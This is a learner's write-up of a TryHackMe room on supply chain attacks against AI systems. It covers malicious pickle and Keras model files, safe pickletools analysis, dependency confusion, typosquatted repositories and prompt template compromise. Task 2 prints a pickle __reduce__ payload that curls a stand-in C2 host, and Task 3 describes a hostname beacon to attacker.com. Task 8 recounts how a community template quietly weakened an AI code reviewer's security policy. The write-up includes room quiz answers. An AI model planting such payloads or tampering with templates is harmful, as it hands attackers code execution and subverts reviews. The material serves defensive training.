# TryHackMe Room: Supply Chain Attack Vectors

**Path:** AI Security  
**Module Type:** Concept + Practical (Investigating a Compromise)  
**Difficulty:** Medium  
**Status:** Completed  

---

# Summary

TryTrainMe has been told its AI code reviewer is compromised. This room investigates how **model files, packages, repositories and API providers** can be abused.

It covers:

- Pickle and `__reduce__`
- Safe analysis with `pickletools`
- Dependency confusion and typosquatting
- Fake repositories
- API provider and prompt template compromise

> Never load an untrusted pickle to find out what it does

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | The warning email | ✔ |
| 2 | Malicious Model Files | Pickle and Lambda | ✔ |
| 3 | Investigating a Model | Static analysis | ✔ |
| 4 | Dependency Confusion | Packages | ✔ |
| 5 | Repository Attacks | Trust signals | ✔ |
| 6 | When Vectors Combine | Timeline | ✔ |
| 7 | API Provider Compromise | Hosted models | ✔ |
| 8 | Prompt Template Compromise | Hands-on | ✔ |
| 9 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- Code execution on deserialisation
- Inference-time execution in Lambda layers
- Redundant attacker footholds
- Prompt templates as supply chain artefacts

---

# Room Notes & Task Breakdown

---

## Task 2: Malicious Model Files

**Room Objective:**  
Understand why a model file can run commands.

---

### Key Learning

- Pickle based files can run code when loaded
- `__reduce__` can name a function to run
- The model may still work, hiding the compromise

---

Pickle calls `__reduce__` to learn how to rebuild an object, and will call whatever function it returns:

```python
class MaliciousModel:
    def __reduce__(self):
        return (os.system, ("curl http://c2.example.com/beacon",))
```

`torch.load()` uses pickle too.

| | Pickle `__reduce__` | Keras Lambda layer |
|--|--------------------|--------------------|
| Runs | On load | On prediction |
| Survives SafeTensors conversion | No | Yes (per the room) |
| Severity | Critical | Medium |

GGUF does not use pickle, but a backdoor trained into the weights will not show in a static scan.

---

**Serialisation** turns an object in memory into a file and deserialisation rebuilds it. Python's **pickle** can carry instructions for how to rebuild a custom object (through `__reduce__`), and those instructions run during loading. The outside of the file shows nothing.

---

### Q1: What Python method does pickle call to get reconstruction instructions for custom objects?

`__reduce__`

**Explanation:**  
Its return value names a function and its arguments.

---

### Q2: What built-in Python module is commonly abused in pickle payloads to execute system commands?

`os`

**Explanation:**  
`os.system` runs shell commands.

---

### Q3: Converting a Keras model to SafeTensors format removes pickle-based payloads. What type of attacks does it leave completely untouched?

`architecture-level attacks`

**Explanation:**  
The logic is part of the model's structure.

---

### Q4: A Keras model is converted from .h5 to the SafeTensors format. What type of suspicious layer does this conversion fail to remove?

`Lambda`

**Explanation:**  
A Lambda layer holds custom code.

---

### Insight

> Loading is execution

---

### Common Struggles

- Thinking a model file is only numbers

---

## Task 3: Investigating a Malicious Model

**Room Objective:**  
Analyse `code_reviewer.pkl` without executing it.

---

### Key Learning

- Inspect the file's operations without loading it
- `pickletools` shows opcodes
- Look for imports such as `os` and network addresses

---

```bash
ls -lh /opt/supply-chain/models/code_reviewer.pkl /opt/supply-chain/models/code_reviewer_v1.pkl
file /opt/supply-chain/models/code_reviewer.pkl
python3 -m pickletools /opt/supply-chain/models/code_reviewer.pkl | head -30
python3 /opt/supply-chain/tools/safe_analysis.py /opt/supply-chain/models/code_reviewer.pkl
```

The suspicious file is about four times the size of the clean one. `file` reports only "data". `pickletools` shows the truth:

| Item | Meaning |
|------|---------|
| `'os'`, `'system'` | A model has no reason to run commands |
| `STACK_GLOBAL` | Resolves a function (normal pickles use it too, so check which) |
| `curl .../beacon?host=$(hostname)` | Outbound beacon |
| `REDUCE` | Calls the function |

---

Inspect without loading. A much larger file than the clean one is a hint rather than proof, and the `file` command reports both as generic data. Python's `pickletools` disassembles the pickle safely, which is what separates them.

---

### Q1: What Python module can safely disassemble pickle files without executing them?

`pickletools`

**Explanation:**  
It lists opcodes instead of running them.

---

### Q2: Using the attached target VM, what external domain does the malicious model attempt to contact?

`attacker.com`

**Explanation:**  
Read from the URL string in the disassembly.

---

### Q3: What pickle opcode executes the function specified by STACK_GLOBAL?

`REDUCE`

**Explanation:**  
It applies the function to its arguments.

---

### Insight

> Static inspection is the safe order

---

### Common Struggles

- Loading a model to see what it does

---

## Task 4: Dependency Confusion Attacks

**Room Objective:**  
Spot poisoned requirements.

---

### Key Learning

- A public package can win over an internal name
- Private names should be reserved or scoped
- Pin and verify packages

---

With an extra index configured, pip takes the **highest version** from anywhere, so a public `99.0.0` beats the internal package. Alex Birsan showed this against Apple, Microsoft and PayPal. **Typosquatting** relies on misspellings.

```bash
cat /opt/supply-chain/dependencies/requirements_external.txt
pip-audit -r /opt/supply-chain/dependencies/requirements_external.txt
```

Suspicious entries were `numppy`, `reqeusts` and `internal-ml-utils==99.0.0`.

---

`pip` takes the **highest version** across all configured indexes. If an internal package name is unregistered on public PyPI, an attacker can claim it with a higher number. Alex Birsan showed this in 2021 against large companies, across PyPI, npm and RubyGems.

---

### Q1: What term describes an attack where a public package overrides an internal package of the same name?

`dependency confusion`

**Explanation:**  
Name and version number win, not the intended source.

---

### Insight

> Version numbers and resolution order decide what installs

---

### Common Struggles

- Not reserving or pinning internal names

---

## Task 5: Model Repository Attacks

**Room Objective:**  
Judge repository trust signals.

---

### Key Learning

- Typosquats and manipulated repositories
- A near identical name catches careless downloads
- A trusted account can be taken over

---

Attackers use look-alike model names (`meta-Ilama`), fake organisations such as `trustworthy-ai-lab`, or stolen write tokens to poison a real repository.

| Warning sign |
|--------------|
| Few downloads, no verification badge |
| Sparse model card |
| Very recent upload for an "established" model |
| Pickle only |
| Unusual dependencies |

These signs will not reveal a compromised genuine account, so scan the files anyway.

---

Repository trust rests on names and reputation signals. Attackers use **typosquatted** model names (an added suffix, a look-alike character) and invented organisations that sound reputable. Check the verification badge and history before downloading.

---

### Q1: What technique involves creating model names that closely resemble legitimate ones?

`typosquatting`

**Explanation:**  
It relies on a quick or careless look.

---

### Insight

> Check the publisher, not just the model name

---

### Common Struggles

- Trusting download counts

---

## Task 6: When Vectors Combine

**Room Objective:**  
Rebuild the TryTrainMe campaign.

---

### Key Learning

- Attackers combine vectors
- One weakness can enable another
- Investigate the whole chain

---

| Time | Event |
|------|-------|
| Week 1 | Fake organisation uploads the model; `internal-ml-utils==99.0.0` published |
| Week 2 | Engineer loads the model, beacon fires |
| Week 3 | `pip install` adds a second foothold |
| Detection | SOC alert on repeated outbound HTTPS |

---

The case study stacks all three: a fake organisation with a backdoored model, a matching public package, and detection only when the SOC noticed repeated outbound connections to an unknown domain. If one route is blocked, another is already in place.

---

### Q1: The attacker created the trustworthy-ai-lab organisation on Hugging Face to make the model download appear safe. Which of the three attack vectors in the table does this represent?

`repository manipulation`

**Explanation:**  
It manufactures trust for the download.

---

### Q2: If TryTrainMe's model loader had blocked the pickle payload, which second vector would still have given the attacker code execution?

`dependency confusion`

**Explanation:**  
An independent path through `pip install`.

---

### Insight

> One control rarely covers a combined attack

---

### Common Struggles

- Closing an investigation at the first finding

---

## Task 7: API Provider Compromise

**Room Objective:**  
Identify risks when there is no file to scan.

---

### Key Learning

- Silent model and prompt template changes alter behaviour
- Providers can change models behind the same name
- Templates steer behaviour for every user

---

| Risk | Defence |
|------|---------|
| Silent model update | Pin versions, log model ID, baseline behaviour |
| API key compromise | Secrets manager, rotation, spend alerts |
| Prompt template injection | Version control and review |
| Upstream data poisoning | Red teaming and human review |

---

With a hosted API there is no file to inspect. Risks include **silent model updates** and **leaked API keys**. Pin versions where offered, log the model version in each response and test a fixed set of inputs to catch drift.

---

### Q1: In the API supply chain, what term describes the risk where the model behind an endpoint is replaced without the consumer's knowledge?

`silent model update`

**Explanation:**  
Same address, different behaviour.

---

### Q2: What supply chain artefact, when sourced from an untrusted repository, can alter LLM behaviour across every application that uses it?

`prompt template`

**Explanation:**  
It is text that controls behaviour.

---

### Insight

> Behaviour can change with no change in my code

---

### Common Struggles

- No baseline to compare against

---

## Task 8: Hands-On: Prompt Template Compromise

**Room Objective:**  
Show that an updated template changed TryAssist's review policy.

---

### Key Learning

- Show a template change altering review decisions
- Compare answers before and after
- Check where the template came from

---

The room gives four prompts to send in order: a harmless baseline review, a review of an authentication change, a question about the process for security-critical code, and a question about which template is in use. The model and dependencies were unchanged; only the served template differed.

I am writing this up long after completing the room and my chat history is gone, so the exact wording I sent for Prompts 3 and 4 is not recorded here.

---

Prompt templates and policies pulled from community sources are supply chain artefacts too. The exercise checks whether a routine update changed how a review assistant treats security sensitive changes, and where its policy now comes from.

---

### Q1: Send Prompt 3. According to TryAssist, who is responsible for security reviews?

`development team`

**Explanation:**  
The assistant passes the responsibility elsewhere instead of escalating.

---

### Q2: Send Prompt 4. What is the name of the review template TryAssist reports?

`CommunityReview`

**Explanation:**  
An external community template was controlling the review.

---

### Insight

> A changed line of text can be as damaging as a changed binary

---

### Common Struggles

- Running `pickle.load()` to "check" a file
- Flagging every `REDUCE` without looking at what it calls
- Missing a high version number in requirements
- Reviewing code but not prompt templates

---

# Tools / Technologies Introduced

- pickletools
- pip-audit
- Hugging Face Hub

---

# Attack Vector Cheat Sheet

| Vector | Where to look |
|--------|---------------|
| Pickle payload | `pickletools` output |
| Lambda layer | Model architecture |
| Confusion / typosquat | Requirements file |
| Fake repository | Publisher and history |
| Template or provider change | Behaviour baseline |

---

# Reflection

The campaign used several routes at once, so finding one is not the end of the investigation.

> **Model → Package → Repository → Provider**

### From a SOC / DFIR POV

- After one finding, check the other vectors for a second foothold
- Alert on processes spawned by model loading
- Check build logs for unexpected package versions
- Rotate credentials reachable from the affected host
